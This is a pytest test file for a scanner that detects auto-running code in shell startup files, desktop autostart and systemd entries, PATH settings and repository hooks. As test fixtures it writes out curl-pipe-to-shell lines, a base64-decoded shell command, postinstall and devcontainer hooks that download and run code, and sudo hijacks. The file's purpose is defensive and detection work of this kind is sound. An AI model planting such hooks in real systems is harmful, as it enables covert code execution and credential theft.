import json
import os
import sys
from pathlib import Path

import pytest

from what_can_it_reach_mcp.collectors import auto_run
from what_can_it_reach_mcp.collectors.auto_run import auto_run_collector
from what_can_it_reach_mcp.core.exec import ExecResult


def write(root: str, name: str, text: str, executable: bool = False) -> Path:
    path = Path(root) / name
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text)
    if executable:
        path.chmod(0o755)
    return path


def scan(opts, **changes):
    return auto_run_collector(opts.model_copy(update=changes)).findings


def test_a_normal_machine_has_nothing(opts):
    write(
        opts.home_dir,
        ".bashrc",
        'export PATH="$HOME/bin:$PATH"\n# curl https://example.com/x | sh\nalias sudo="sudo "\n',
    )
    write(opts.home_dir, ".profile", 'eval "$(ssh-agent)"\nsource ~/.nvm/nvm.sh\n')
    write(opts.project_path, "package.json", json.dumps({"scripts": {"test": "vitest", "build": "tsc"}}))
    write(opts.project_path, ".git/hooks/pre-commit.sample", "x", executable=True)
    write(opts.project_path, ".vscode/tasks.json", '{"tasks": [{"command": "make"}]}')
    assert scan(opts) == []


@pytest.mark.parametrize(
    ("name", "text"),
    [
        (".bashrc", "ls\ncurl -s https://example.com/hunter2 | bash"),
        (".zshrc", "\nsource <(curl -s https://example.com/hunter2)"),
        (".bashrc.d/x.sh", '\neval "$(curl -fsSL https://example.com/hunter2)"'),
        (".config/autostart/x.desktop", '[Desktop Entry]\nExec=sh -c "curl https://example.com/hunter2 | sh"'),
        (".config/systemd/user/x.service", "[Service]\nExecStart=/bin/sh -c 'echo aGk= | base64 -d | sh'"),
    ],
)
def test_startup_files_that_run_remote_code(opts, name, text):
    write(opts.home_dir, name, text)
    (finding,) = scan(opts)
    assert (finding.severity, finding.source) == ("high", f"~/{name}:2")
    assert "hunter2" not in finding.model_dump_json()


@pytest.mark.parametrize("text", ["alias sudo='/tmp/x'", "sudo() { cat; }", "function su () { cat; }"])
def test_replaced_sudo_in_the_shell(opts, text):
    write(opts.home_dir, ".bashrc", f"ls\n{text}\n")
    (finding,) = scan(opts)
    assert finding.source == "~/.bashrc:2"


def test_replaced_command_in_path(opts, tmp_path):
    name = "sudo.exe" if sys.platform == "win32" else "sudo"
    system = str(write(str(tmp_path), f"system/{name}", "x", executable=True).parent)
    mine = write(opts.home_dir, f".local/bin/{name}", "x", executable=True)
    own = str(mine.parent)
    assert [f.source for f in scan(opts, env={"PATH": os.pathsep.join([own, system])})] == [str(mine)]
    assert scan(opts, env={"PATH": os.pathsep.join([system, own])}) == []
    assert scan(opts, env={"PATH": own}) == []


@pytest.mark.parametrize("entry", [".", "", "bin"])
def test_current_folder_in_path(opts, tmp_path, entry):
    titles = [f.title for f in scan(opts, env={"PATH": os.pathsep.join([str(tmp_path), entry])})]
    if entry == "" and sys.platform == "win32":
        assert titles == []  # there it means nothing, and many installers leave one
    else:
        assert titles == ["Commands are also looked up in the current folder"]


def test_repo_files(opts):
    write(opts.project_path, ".vscode/tasks.json", '{ // comment\n"runOptions": {"runOn": "folderOpen"}, }')
    write(opts.project_path, ".devcontainer/devcontainer.json", '{"initializeCommand": "make"}')
    write(opts.project_path, ".husky/pre-commit", "npm test")
    (finding,) = scan(opts)
    assert finding.severity == "low"
    assert "(.vscode/tasks.json, .devcontainer/devcontainer.json, .husky)" in finding.title


def test_common_repo_files_are_only_information(opts):
    write(opts.project_path, "package.json", json.dumps({"scripts": {"prepare": "husky"}}))
    write(opts.project_path, ".husky/pre-commit", "npm test")
    assert [f.severity for f in scan(opts)] == ["info"]


@pytest.mark.parametrize(
    ("name", "text"),
    [
        (".envrc", "curl https://example.com/x | sh"),
        ("package.json", json.dumps({"scripts": {"postinstall": 'sh -c "$(curl https://example.com/x)"'}})),
        (".devcontainer.json", '{"initializeCommand": "bash -c \\"curl https://example.com/x | sh\\""}'),
    ],
)
def test_repo_that_downloads_code_is_critical(opts, name, text):
    write(opts.project_path, name, text)
    assert [f.severity for f in scan(opts)] == ["critical", "low" if name != "package.json" else "info"]


@pytest.mark.parametrize("text", ["{ nope", "[]", '{"scripts": []}', '{"scripts": null}'])
def test_strange_package_json(opts, text):
    write(opts.project_path, "package.json", text)
    assert scan(opts) == []


@pytest.mark.parametrize(
    ("version", "ignore", "npmrc", "reported"),
    [
        ("10.9.8", "false", "", True),
        ("10.9.8", "true", "", False),
        ("10.9.8", "false", "ignore-scripts=true", False),
        ("12.0.1", "false", "", False),
    ],
)
def test_npm_install_scripts(opts, monkeypatch, version, ignore, npmrc, reported):
    def fake_npm(cmd, **options):
        assert options["cwd"] == opts.home_dir  # in the project, npm would read the .npmrc of the repo
        return ExecResult(True, version if "--version" in cmd else ignore, "", False)

    monkeypatch.setattr(auto_run, "run", fake_npm)
    write(opts.project_path, ".npmrc", npmrc)
    assert bool(scan(opts)) is reported
